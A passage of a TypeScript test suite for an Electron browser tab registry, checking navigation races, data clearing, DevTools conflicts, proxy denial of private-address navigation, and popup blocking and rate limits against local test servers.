          remainingHistory: registry
            .queryHistory({ offset: 0, limit: 10 })
            .items.map((item) => item.title),
          firstHadBackstack,
          firstDestroyed: firstRemote.isDestroyed(),
          secondDestroyed: secondRemote.isDestroyed(),
          retainedCookies: await browserSession.cookies.get({ url: 'https://iana.org/' }),
        }
      }, origin)
      assert.deepEqual(result.tabs, [result.localId])
      assert.equal(result.missingOriginRejected, true)
      assert.deepEqual(result.stateAfterInvalidClear, { tabs: 3, history: 2, cookie: true })
      assert.equal(result.firstHadBackstack, true)
      assert.equal(result.deleted, 1)
      assert.deepEqual(result.remainingHistory, ['Retained visit'])
      assert.equal(result.firstDestroyed, true)
      assert.equal(result.secondDestroyed, true)
      assert.equal(
        result.retainedCookies.some((cookie) => cookie.name === 'retained-site'),
        true
      )
    } finally {
      await application.close()
      fixture.closeAllConnections()
      await new Promise<void>((resolve) => fixture.close(() => resolve()))
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'a staged cross-domain load cannot commit after site-data clearing has passed its tab snapshot',
  { timeout: 30_000 },
  async () => {
    const fixture = createServer((_incoming, response) => response.end('<title>Local page</title>'))
    fixture.listen(0, '127.0.0.1')
    await once(fixture, 'listening')
    const address = fixture.address()
    assert.ok(address && typeof address !== 'string')
    const origin = `http://127.0.0.1:${address.port}`
    const temporary = await mkdtemp(join(tmpdir(), 'browser-staged-clear-race-'))
    const application = await launchRegistryProbe(origin, temporary)
    try {
      const result = await application.evaluate(async (electron, url) => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open' })
        await registry.dispatch({ kind: 'close', tabId: registry.snapshot().activeTabId! })
        await registry.dispatch({ kind: 'open', input: `${url}/local` })
        const tabId = registry.snapshot().activeTabId!
        const original = registry.target(tabId)
        let releaseLoad!: () => void
        let loadStarted!: () => void
        const deferredLoad = new Promise<void>((resolve) => {
          releaseLoad = resolve
        })
        const started = new Promise<void>((resolve) => {
          loadStarted = resolve
        })
        const intercept = (_event: Electron.Event, contents: WebContents) => {
          electron.app.removeListener('web-contents-created', intercept)
          Object.defineProperty(contents, 'loadURL', {
            value: async () => {
              loadStarted()
              await deferredLoad
            },
          })
        }
        electron.app.on('web-contents-created', intercept)
        const navigating = registry
          .dispatch({ kind: 'navigate', tabId, input: 'https://example.org/' })
          .then(
            () => 'committed',
            (error) => String(error)
          )
        const stage = await Promise.race([
          started.then(() => 'started'),
          new Promise<string>((resolve) => setTimeout(() => resolve('not-started'), 5_000)),
        ])
        if (stage !== 'started') {
          electron.app.removeListener('web-contents-created', intercept)
          releaseLoad()
          return {
            outcome: stage,
            samePage: registry.target(tabId) === original,
            url: registry.snapshot().tabs[0]?.url,
          }
        }
        await registry.clearData({ kind: 'clear-site-data', origin: 'https://example.org' })
        releaseLoad()
        const outcome = await navigating
        return {
          outcome,
          samePage: registry.target(tabId) === original,
          url: registry.snapshot().tabs[0]?.url,
        }
      }, origin)
      assert.match(result.outcome, /cdp_busy/)
      assert.equal(result.samePage, true)
      assert.equal(result.url, `${origin}/local`)
    } finally {
      await application.close()
      fixture.closeAllConnections()
      await new Promise<void>((resolve) => fixture.close(() => resolve()))
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'history-only clearing excludes a delayed staged navigation without cancelling the page',
  { timeout: 30_000 },
  async () => {
    const fixture = createServer((_incoming, response) => response.end('<title>Local page</title>'))
    fixture.listen(0, '127.0.0.1')
    await once(fixture, 'listening')
    const address = fixture.address()
    assert.ok(address && typeof address !== 'string')
    const origin = `http://127.0.0.1:${address.port}`
    const temporary = await mkdtemp(join(tmpdir(), 'browser-staged-history-clear-'))
    const application = await launchRegistryProbe(origin, temporary)
    try {
      const result = await application.evaluate(async (electron, url) => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open', input: `${url}/local` })
        const tabId = registry.snapshot().activeTabId!
        let releaseLoad!: () => void
        let loadStarted!: () => void
        const deferredLoad = new Promise<void>((resolve) => {
          releaseLoad = resolve
        })
        const started = new Promise<void>((resolve) => {
          loadStarted = resolve
        })
        const intercept = (_event: Electron.Event, contents: WebContents) => {
          electron.app.removeListener('web-contents-created', intercept)
          Object.defineProperty(contents, 'loadURL', {
            value: async (destination: string) => {
              loadStarted()
              await deferredLoad
              Object.defineProperty(contents, 'getURL', {
                value: () => destination,
                configurable: true,
              })
              contents.emit('did-navigate', {} as Electron.Event, destination, 200)
              contents.emit('dom-ready')
            },
          })
        }
        electron.app.on('web-contents-created', intercept)
        const navigating = registry
          .dispatch({ kind: 'navigate', tabId, input: 'https://example.org/late' })
          .then(
            () => 'committed',
            (error) => String(error)
          )
        await started
        await registry.clearData({ kind: 'clear-history' })
        releaseLoad()
        const outcome = await navigating
        return {
          outcome,
          url: registry.snapshot().tabs[0]?.url,
          history: registry.queryHistory({ offset: 0, limit: 10 }).items.map((visit) => visit.url),
        }
      }, origin)
      assert.equal(result.outcome, 'committed')
      assert.equal(result.url, 'https://example.org/late')
      assert.deepEqual(result.history, [])
    } finally {
      await application.close()
      fixture.closeAllConnections()
      await new Promise<void>((resolve) => fixture.close(() => resolve()))
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'navigation commits without waiting for a stalled subresource and remains replaceable',
  { timeout: 30_000 },
  async () => {
    const fixture = createServer((request, response) => {
      if (request.url === '/asset') return
      response.setHeader('Content-Type', 'text/html')
      response.end(
        request.url === '/slow' ? '<title>Slow</title><img src="/asset">' : '<title>Next</title>'
      )
    })
    fixture.listen(0, '127.0.0.1')
    await once(fixture, 'listening')
    const address = fixture.address()
    assert.ok(address && typeof address !== 'string')
    const origin = `http://127.0.0.1:${address.port}`
    const temporary = await mkdtemp(join(tmpdir(), 'browser-navigation-pending-'))
    const application = await launchRegistryProbe(origin, temporary)
    try {
      const result = await application.evaluate(async (_electron, url) => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open' })
        const tabId = registry.snapshot().activeTabId!
        const staged = registry.dispatch({ kind: 'navigate', tabId, input: `${url}/slow` })
        const stagedOutcome = await Promise.race([
          staged.then(
            () => 'committed',
            () => 'failed'
          ),
          new Promise<string>((resolve) => setTimeout(() => resolve('pending'), 2_000)),
        ])
        const stagedUrl = registry.snapshot().tabs[0]?.url
        const next = registry.dispatch({ kind: 'navigate', tabId, input: `${url}/next` })
        const nextOutcome = await Promise.race([
          next.then(
            () => 'committed',
            () => 'failed'
          ),
          new Promise<string>((resolve) => setTimeout(() => resolve('pending'), 2_000)),
        ])
        return { stagedOutcome, stagedUrl, nextOutcome, finalUrl: registry.snapshot().tabs[0]?.url }
      }, origin)
      assert.deepEqual(result, {
        stagedOutcome: 'committed',
        stagedUrl: `${origin}/slow`,
        nextOutcome: 'committed',
        finalUrl: `${origin}/next`,
      })
    } finally {
      await application.close()
      fixture.closeAllConnections()
      await new Promise<void>((resolve) => fixture.close(() => resolve()))
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'superseding a staged navigation releases a page whose main document never commits',
  { timeout: 30_000 },
  async () => {
    const fixture = createServer((_request, response) => {
      response.setHeader('Content-Type', 'text/html')
      response.end('<title>Next</title>')
    })
    fixture.listen(0, '127.0.0.1')
    await once(fixture, 'listening')
    const address = fixture.address()
    assert.ok(address && typeof address !== 'string')
    const origin = `http://127.0.0.1:${address.port}`
    const temporary = await mkdtemp(join(tmpdir(), 'browser-staged-supersede-'))
    const application = await launchRegistryProbe(origin, temporary)
    try {
      const result = await application.evaluate(async (electron, url) => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open' })
        const tabId = registry.snapshot().activeTabId!
        let stageStarted!: () => void
        const started = new Promise<void>((resolve) => {
          stageStarted = resolve
        })
        const firstStage: { contents: WebContents | null } = { contents: null }
        const intercept = (_event: Electron.Event, contents: WebContents) => {
          electron.app.removeListener('web-contents-created', intercept)
          firstStage.contents = contents
          Object.defineProperty(contents, 'loadURL', {
            value: () => {
              stageStarted()
              return new Promise<void>(() => undefined)
            },
          })
        }
        electron.app.on('web-contents-created', intercept)
        const first = registry.dispatch({ kind: 'navigate', tabId, input: `${url}/stall` }).then(
          () => 'committed',
          () => 'cancelled'
        )
        await started
        await registry.dispatch({ kind: 'navigate', tabId, input: `${url}/next` })
        const firstOutcome = await Promise.race([
          first,
          new Promise<string>((resolve) => setTimeout(() => resolve('pending'), 2_000)),
        ])
        return {
          firstOutcome,
          destroyed: firstStage.contents?.isDestroyed(),
          url: registry.snapshot().tabs[0]?.url,
        }
      }, origin)
      assert.deepEqual(result, {
        firstOutcome: 'cancelled',
        destroyed: true,
        url: `${origin}/next`,
      })
    } finally {
      await application.close()
      fixture.closeAllConnections()
      await new Promise<void>((resolve) => fixture.close(() => resolve()))
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'destroying a staged WebContents aborts its pending load without replacing the registered tab',
  { timeout: 30_000 },
  async () => {
    const fixture = createServer((_request, response) => response.end('<title>Next</title>'))
    fixture.listen(0, '127.0.0.1')
    await once(fixture, 'listening')
    const address = fixture.address()
    assert.ok(address && typeof address !== 'string')
    const origin = `http://127.0.0.1:${address.port}`
    const temporary = await mkdtemp(join(tmpdir(), 'browser-stage-destroy-'))
    const application = await launchRegistryProbe(origin, temporary)
    try {
      const result = await application.evaluate(async (electron, url) => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open' })
        const tabId = registry.snapshot().activeTabId!
        const original = registry.target(tabId)
        let stagedContents: WebContents | null = null
        let stageStarted!: () => void
        const started = new Promise<void>((resolve) => {
          stageStarted = resolve
        })
        const intercept = (_event: Electron.Event, contents: WebContents) => {
          electron.app.removeListener('web-contents-created', intercept)
          stagedContents = contents
          Object.defineProperty(contents, 'loadURL', {
            value: () => {
              stageStarted()
              return new Promise<void>(() => undefined)
            },
          })
        }
        electron.app.on('web-contents-created', intercept)
        const navigation = registry
          .dispatch({ kind: 'navigate', tabId, input: `${url}/stall` })
          .then(
            () => 'committed',
            () => 'cancelled'
          )
        await started
        stagedContents!.close({ waitForBeforeUnload: false })
        const outcome = await Promise.race([
          navigation,
          new Promise<string>((resolve) => setTimeout(() => resolve('pending'), 2_000)),
        ])
        return {
          outcome,
          sameTarget: registry.target(tabId) === original,
          stagedDestroyed: stagedContents!.isDestroyed(),
        }
      }, origin)
      assert.deepEqual(result, { outcome: 'cancelled', sameTarget: true, stagedDestroyed: true })
    } finally {
      await application.close()
      fixture.closeAllConnections()
      await new Promise<void>((resolve) => fixture.close(() => resolve()))
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'a later failed visit to a former download URL is not hidden by its handoff',
  { timeout: 30_000 },
  async () => {
    const fixture = createServer((request, response) => {
      if (request.url !== '/file') {
        response.setHeader('Content-Type', 'text/html')
        response.end('<title>Page</title>')
        return
      }
      response.setHeader('Content-Disposition', 'attachment; filename="file.txt"')
      response.end('download')
    })
    fixture.listen(0, '127.0.0.1')
    await once(fixture, 'listening')
    const address = fixture.address()
    assert.ok(address && typeof address !== 'string')
    const origin = `http://127.0.0.1:${address.port}`
    const temporary = await mkdtemp(join(tmpdir(), 'browser-download-stale-'))
    const application = await launchRegistryProbe(origin, temporary)
    try {
      const result = await application.evaluate(async (_electron, url) => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open', input: `${url}/page` })
        const tabId = registry.snapshot().activeTabId!
        const contents = registry.target(tabId)
        contents.session.on('will-download', (_event, item) => item.cancel())
        await registry.dispatch({ kind: 'navigate', tabId, input: `${url}/file` })
        const restored = new Promise<void>((resolve) => {
          const onNavigate = (_event: Electron.Event, destination: string) => {
            if (destination !== `${url}/page?again`) return
            contents.removeListener('did-navigate', onNavigate)
            resolve()
          }
          contents.on('did-navigate', onNavigate)
        })
        void contents
          .executeJavaScript(`location.href = ${JSON.stringify(`${url}/page?again`)}`)
          .catch(() => undefined)
        await restored
        contents.emit('did-fail-load', {} as Electron.Event, -2, 'ERR_FAILED', `${url}/file`, true)
        return registry.snapshot().tabs[0]?.navigationError
      }, origin)
      assert.equal(result, 'navigation_failed')
    } finally {
      await application.close()
      fixture.closeAllConnections()
      await new Promise<void>((resolve) => fixture.close(() => resolve()))
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'DevTools claims its tab before debugger detach observers can reattach',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-devtools-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const result = await application.evaluate(async (electron) => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry, browserWindow } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open' })
        const tabId = registry.snapshot().activeTabId!
        registry.attach(tabId)
        const events: { reason: string; retry: string }[] = []
        registry.onDebuggerDetach((_tabId, reason) => {
          let retry = 'attached'
          try {
            registry.attach(tabId)
          } catch (error) {
            retry = String(error)
          }
          events.push({ reason, retry })
        })
        await registry.dispatch({ kind: 'devtools', tabId, open: true })
        const snapshot = registry.snapshot()
        const main = browserWindow.webContents.isDevToolsOpened()
        await registry.dispatch({ kind: 'close', tabId })
        return {
          events,
          snapshot,
          main,
          windowCount: electron.BrowserWindow.getAllWindows().length,
        }
      })
      assert.equal(result.main, false)
      assert.equal(result.windowCount, 1)
      assert.ok(
        result.events.some(
          (event) =>
            event.reason === 'devtools_conflict' && event.retry.includes('devtools_conflict')
        )
      )
      assert.equal(result.snapshot.tabs[0].cdpStatus, 'devtools_conflict')
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'denied cross-domain navigation preserves the original local page and history',
  { timeout: 30_000 },
  async () => {
    const fixture = createServer((_incoming, response) => {
      response.setHeader('Content-Type', 'text/html')
      response.end('<title>Local page</title>')
    })
    fixture.listen(0, '127.0.0.1')
    await once(fixture, 'listening')
    const address = fixture.address()
    assert.ok(address && typeof address !== 'string')
    const origin = `http://127.0.0.1:${address.port}`
    const temporary = await mkdtemp(join(tmpdir(), 'browser-denied-navigation-'))
    let application: Awaited<ReturnType<typeof _electron.launch>> | undefined
    try {
      application = await launchRegistryProbe(origin, temporary)
      const result = await application.evaluate(async (_electron, url) => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        const first = await registry.dispatch({ kind: 'open', input: url + '/first' })
        const tabId = first.activeTabId!
        await registry.dispatch({ kind: 'navigate', tabId, input: url + '/second' })
        const original = registry.target(tabId)
        const before = registry.snapshot().tabs[0]
        let error = ''
        try {
          await registry.dispatch({ kind: 'navigate', tabId, input: 'http://127.0.0.1:1/denied' })
        } catch (caught) {
          error = String(caught)
        }
        const after = registry.snapshot().tabs[0]
        return {
          error,
          samePage: registry.target(tabId) === original,
          destroyed: original.isDestroyed(),
          before: { url: before.url, title: before.title, canGoBack: before.canGoBack },
          after: { url: after.url, title: after.title, canGoBack: after.canGoBack },
        }
      }, origin)
      assert.match(result.error, /permission_denied/)
      assert.equal(result.samePage, true)
      assert.equal(result.destroyed, false)
      assert.deepEqual(result.after, {
        url: origin + '/second',
        title: 'Local page',
        canGoBack: true,
      })
      assert.deepEqual(result.after, result.before)
    } finally {
      await application?.close()
      fixture.closeAllConnections()
      await new Promise<void>((resolve) => fixture.close(() => resolve()))
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'DNS-private alias denied by the real proxy preserves the original local page and history',
  { timeout: 30_000 },
  async () => {
    const fixture = createServer((incoming, response) => {
      if (incoming.url === '/forbidden') response.statusCode = 403
      if (incoming.url === '/forbidden')
        response.setHeader('x-scholarseed-proxy-error', 'permission_denied')
      response.setHeader('Content-Type', 'text/html')
      response.end(
        incoming.url === '/forbidden' ? '<title>Site 403</title>' : '<title>Local page</title>'
      )
    })
    fixture.listen(0, '127.0.0.1')
    await once(fixture, 'listening')
    const address = fixture.address()
    assert.ok(address && typeof address !== 'string')
    const origin = `http://127.0.0.1:${address.port}`
    const temporary = await mkdtemp(join(tmpdir(), 'browser-private-alias-'))
    let application: Awaited<ReturnType<typeof _electron.launch>> | undefined
    try {
      application = await launchRegistryProbe(origin, temporary, true)
      const result = await application.evaluate(async (_electron, url) => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        const first = await registry.dispatch({ kind: 'open', input: url + '/first' })
        const tabId = first.activeTabId!
        await registry.dispatch({ kind: 'navigate', tabId, input: url + '/second' })
        const original = registry.target(tabId)
        const before = registry.snapshot().tabs[0]
        let error = ''
        try {
          await registry.dispatch({
            kind: 'navigate',
            tabId,
            input: 'http://private-alias.example/denied',
          })
        } catch (caught) {
          error = String(caught)
        }
        const after = registry.snapshot().tabs[0]
        await registry.dispatch({ kind: 'open' })
        const remoteTabId = registry.snapshot().activeTabId!
        const remotePage = registry.target(remoteTabId)
        await registry.dispatch({ kind: 'navigate', tabId: remoteTabId, input: url + '/forbidden' })
        const siteForbidden = registry.snapshot().tabs.find((tab) => tab.tabId === remoteTabId)!
        return {
          error,
          lookups: (globalThis as unknown as { privateLookupCount: number }).privateLookupCount,
          samePage: registry.target(tabId) === original,
          destroyed: original.isDestroyed(),
          before: { url: before.url, title: before.title, canGoBack: before.canGoBack },
          after: { url: after.url, title: after.title, canGoBack: after.canGoBack },
          siteForbidden: {
            committed: registry.target(remoteTabId) !== remotePage,
            url: siteForbidden.url,
            title: siteForbidden.title,
          },
        }
      }, origin)
      assert.ok(result.lookups > 0, 'the proxy must resolve the public-looking hostname')
      assert.match(result.error, /permission_denied/)
      assert.equal(result.samePage, true)
      assert.equal(result.destroyed, false)
      assert.deepEqual(result.after, result.before)
      assert.deepEqual(result.siteForbidden, {
        committed: true,
        url: origin + '/forbidden',
        title: 'Site 403',
      })
    } finally {
      await application?.close()
      fixture.closeAllConnections()
      await new Promise<void>((resolve) => fixture.close(() => resolve()))
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'failed cross-domain upstream preserves the original remote page',
  { timeout: 30_000 },
  async () => {
    const fixture = createServer((_incoming, response) => response.end('<title>Local page</title>'))
    fixture.listen(0, '127.0.0.1')
    await once(fixture, 'listening')
    const address = fixture.address()
    assert.ok(address && typeof address !== 'string')
    const origin = `http://127.0.0.1:${address.port}`
    const temporary = await mkdtemp(join(tmpdir(), 'browser-failed-transition-'))
    let application: Awaited<ReturnType<typeof _electron.launch>> | undefined
    let fixtureClosed = false
    try {
      application = await launchRegistryProbe(origin, temporary)
      await application.evaluate(async () => {
        await (globalThis as unknown as BrowserFixture).ready
        await (globalThis as unknown as BrowserFixture).registry.dispatch({ kind: 'open' })
      })
      fixture.closeAllConnections()
      await new Promise<void>((resolve) => fixture.close(() => resolve()))
      fixtureClosed = true
      const result = await application.evaluate(async (_electron, url) => {
        const { registry } = globalThis as unknown as BrowserFixture
        const tabId = registry.snapshot().activeTabId!
        const original = registry.target(tabId)
        const before = registry.snapshot().tabs[0]
        let error = ''
        try {
          await registry.dispatch({ kind: 'navigate', tabId, input: url + '/unreachable' })
        } catch (caught) {
          error = String(caught)
        }
        return {
          error,
          samePage: registry.target(tabId) === original,
          destroyed: original.isDestroyed(),
          before,
          after: registry.snapshot().tabs[0],
        }
      }, origin)
      assert.match(result.error, /navigation_failed/)
      assert.equal(result.samePage, true)
      assert.equal(result.destroyed, false)
      assert.deepEqual(result.after, result.before)
    } finally {
      await application?.close()
      if (!fixtureClosed) {
        fixture.closeAllConnections()
        await new Promise<void>((resolve) => fixture.close(() => resolve()))
      }
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test('local page popups cannot create an unauthorized blank tab', { timeout: 30_000 }, async () => {
  const fixture = createServer((_request, response) => response.end('<title>Local page</title>'))
  fixture.listen(0, '127.0.0.1')
  await once(fixture, 'listening')
  const address = fixture.address()
  assert.ok(address && typeof address !== 'string')
  const origin = `http://127.0.0.1:${address.port}`
  const temporary = await mkdtemp(join(tmpdir(), 'browser-local-popup-'))
  const application = await launchRegistryProbe(origin, temporary)
  try {
    const result = await application.evaluate(async (_electron, url) => {
      await (globalThis as unknown as BrowserFixture).ready
      const { registry } = globalThis as unknown as BrowserFixture
      await registry.dispatch({ kind: 'open', input: `${url}/local` })
      const originalTabId = registry.snapshot().activeTabId
      await registry
        .target(originalTabId!)
        .executeJavaScript(`window.open(${JSON.stringify(`${url}/popup`)}); null`)
      await registry
        .target(originalTabId!)
        .executeJavaScript("window.open('https://example.org/popup'); null")
      await new Promise((resolve) => setTimeout(resolve, 300))
      return {
        originalTabId,
        activeTabId: registry.snapshot().activeTabId,
        tabs: registry.snapshot().tabs.length,
      }
    }, origin)
    assert.equal(result.tabs, 1)
    assert.equal(result.activeTabId, result.originalTabId)
  } finally {
    await application.close()
    fixture.closeAllConnections()
    await new Promise<void>((resolve) => fixture.close(() => resolve()))
    await rm(temporary, { recursive: true, force: true })
  }
})

test(
  'Agent popup leases block window.open until every lease is released',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-agent-popup-fence-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const result = await application.evaluate(async () => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open' })
        const sourceTabId = registry.snapshot().activeTabId!
        const source = registry.target(sourceTabId)
        const popupUrl = 'https://example.org/popup'
        await source.session.protocol.handle('https', () => new Response('<title>Popup</title>'))
        const blocked = registry.blockAgentPopups(sourceTabId)
        const alsoBlocked = registry.blockAgentPopups(sourceTabId)
        await source.executeJavaScript(`window.open(${JSON.stringify(popupUrl)}); null`)
        const whileBlocked = registry.snapshot().tabs.length
        blocked()
        blocked()
        await source.executeJavaScript(`window.open(${JSON.stringify(popupUrl)}); null`)
        const afterOneRelease = registry.snapshot().tabs.length
        alsoBlocked()
        await source.executeJavaScript(`window.open(${JSON.stringify(popupUrl)}); null`)
        for (let attempt = 0; attempt < 100 && registry.snapshot().tabs.length < 2; attempt += 1) {
          await new Promise((resolve) => setTimeout(resolve, 10))
        }
        return { whileBlocked, afterOneRelease, afterAllReleased: registry.snapshot().tabs.length }
      })
      assert.deepEqual(result, { whileBlocked: 1, afterOneRelease: 1, afterAllReleased: 2 })
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'a stale Agent popup lease cannot release the replacement tab lease',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-agent-popup-replace-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const result = await application.evaluate(async () => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open' })
        const sourceTabId = registry.snapshot().activeTabId!
        const source = registry.target(sourceTabId)
        const oldLease = registry.blockAgentPopups(sourceTabId)
        const prototype = Object.getPrototypeOf(source) as {
          loadURL: (url: string) => Promise<void>
          setWindowOpenHandler: (handler: (details: { url: string }) => unknown) => void
        }
        const originalPrototypeLoad = prototype.loadURL
        const originalHandler = prototype.setWindowOpenHandler
        let popupHandler: ((details: { url: string }) => unknown) | null = null
        prototype.setWindowOpenHandler = function (
          this: Electron.WebContents,
          handler: (details: { url: string }) => unknown
        ) {
          popupHandler = handler
          return originalHandler.call(this, handler)
        }
        prototype.loadURL = async function (this: Electron.WebContents, url: string) {
          Object.defineProperty(this, 'getURL', { value: () => url, configurable: true })
          this.emit('did-navigate', {} as Electron.Event, url, 200)
          this.emit('dom-ready')
        }
        try {
          await registry.agentNavigate(
            sourceTabId,
            'https://example.org/page',
            'https://example.org'
          )
          const replacement = registry.target(sourceTabId)
          const handler = popupHandler as ((details: { url: string }) => unknown) | null
          if (!handler) throw new Error('replacement_popup_handler_missing')
          const newLease = registry.blockAgentPopups(sourceTabId)
          oldLease()
          handler({ url: 'https://example.org/popup' })
          const afterOldRelease = registry.snapshot().tabs.length
          newLease()
          handler({ url: 'https://example.org/popup' })
          for (
            let attempt = 0;
            attempt < 100 && registry.snapshot().tabs.length < 2;
            attempt += 1
          ) {
            await new Promise((resolve) => setTimeout(resolve, 10))
          }
          return {
            replaced: replacement !== source,
            afterOldRelease,
            afterNewRelease: registry.snapshot().tabs.length,
          }
        } finally {
          prototype.setWindowOpenHandler = originalHandler
          prototype.loadURL = originalPrototypeLoad
        }
      })
      assert.deepEqual(result, { replaced: true, afterOldRelease: 1, afterNewRelease: 2 })
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'closing a tab retires its Agent popup lease without affecting a new tab',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-agent-popup-close-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const result = await application.evaluate(async () => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open' })
        const oldTabId = registry.snapshot().activeTabId!
        const oldLease = registry.blockAgentPopups(oldTabId)
        await registry.dispatch({ kind: 'close', tabId: oldTabId })
        await registry.dispatch({ kind: 'open' })
        const newTabId = registry.snapshot().activeTabId!
        await registry
          .target(newTabId)
          .session.protocol.handle('https', () => new Response('<title>Popup</title>'))
        const newLease = registry.blockAgentPopups(newTabId)
        oldLease()
        await registry
          .target(newTabId)
          .executeJavaScript("window.open('https://example.org/popup'); null")
        const afterOldRelease = registry.snapshot().tabs.length
        newLease()
        await registry
          .target(newTabId)
          .executeJavaScript("window.open('https://example.org/popup'); null")
        for (let attempt = 0; attempt < 100 && registry.snapshot().tabs.length < 2; attempt += 1) {
          await new Promise((resolve) => setTimeout(resolve, 10))
        }
        return {
          distinctTabs: oldTabId !== newTabId,
          afterOldRelease,
          afterNewRelease: registry.snapshot().tabs.length,
        }
      })
      assert.deepEqual(result, { distinctTabs: true, afterOldRelease: 1, afterNewRelease: 2 })
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'failed public popup navigation does not retain a blank tab',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-failed-popup-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const result = await application.evaluate(async (electron) => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open' })
        const originalTabId = registry.snapshot().activeTabId
        const contents = registry.target(originalTabId!)
        const failed = new Promise<void>((resolve) => {
          const onCreated = (_event: Electron.Event, popup: WebContents) => {
            if (popup === contents) return
            electron.app.removeListener('web-contents-created', onCreated)
            Object.defineProperty(popup, 'loadURL', {
              value: async () => {
                throw new Error('popup navigation failed')
              },
            })
            resolve()
          }
          electron.app.on('web-contents-created', onCreated)
        })
        await contents.executeJavaScript("window.open('https://example.org/popup'); null")
        await failed
        await new Promise((resolve) => setTimeout(resolve, 300))
        return {
          originalTabId,
          activeTabId: registry.snapshot().activeTabId,
          tabs: registry.snapshot().tabs.length,
        }
      })
      assert.equal(result.tabs, 1)
      assert.equal(result.activeTabId, result.originalTabId)
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'popup admission is bounded without limiting manually opened tabs',
  { timeout: 30_000 },
  async () => {
    const temporary = await mkdtemp(join(tmpdir(), 'browser-popup-cap-'))
    const application = await launchRegistryProbe('', temporary)
    try {
      const result = await application.evaluate(async (electron) => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open' })
        const source = registry.target(registry.snapshot().activeTabId!)
        let created = 0
        const hold = (_event: Electron.Event, contents: WebContents) => {
          if (contents === source) return
          created += 1
          Object.defineProperty(contents, 'loadURL', {
            value: () => new Promise<void>(() => undefined),
          })
        }
        electron.app.on('web-contents-created', hold)
        await source.executeJavaScript(
          "for (let attempt = 0; attempt < 24; attempt++) window.open('https://example.org/popup'); null"
        )
        await new Promise((resolve) => setTimeout(resolve, 300))
        electron.app.removeListener('web-contents-created', hold)
        const afterPopups = registry.snapshot().tabs.length
        await registry.dispatch({ kind: 'open' })
        return { created, afterPopups, afterManual: registry.snapshot().tabs.length }
      })
      assert.equal(result.created, 8, JSON.stringify(result))
      assert.equal(result.afterPopups, 1, JSON.stringify(result))
      assert.equal(result.afterManual, result.afterPopups + 1)
    } finally {
      await application.close()
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test('closing a popup source cancels its pending child tab', { timeout: 30_000 }, async () => {
  const temporary = await mkdtemp(join(tmpdir(), 'browser-popup-source-close-'))
  const application = await launchRegistryProbe('', temporary)
  try {
    const result = await application.evaluate(async (electron) => {
      await (globalThis as unknown as BrowserFixture).ready
      const { registry } = globalThis as unknown as BrowserFixture
      await registry.dispatch({ kind: 'open' })
      const sourceTabId = registry.snapshot().activeTabId!
      const source = registry.target(sourceTabId)
      let childCreated!: () => void
      const created = new Promise<void>((resolve) => {
        childCreated = resolve
      })
      let releaseLoad!: () => void
      const hold = (_event: Electron.Event, contents: WebContents) => {
        if (contents === source) return
        electron.app.removeListener('web-contents-created', hold)
        Object.defineProperty(contents, 'loadURL', {
          value: () =>
            new Promise<void>((resolve) => {
              releaseLoad = resolve
              childCreated()
            }),
        })
      }
      electron.app.on('web-contents-created', hold)
      await source.executeJavaScript("window.open('https://example.org/popup'); null")
      await created
      const whilePending = registry.snapshot()
      await registry.dispatch({ kind: 'close', tabId: sourceTabId })
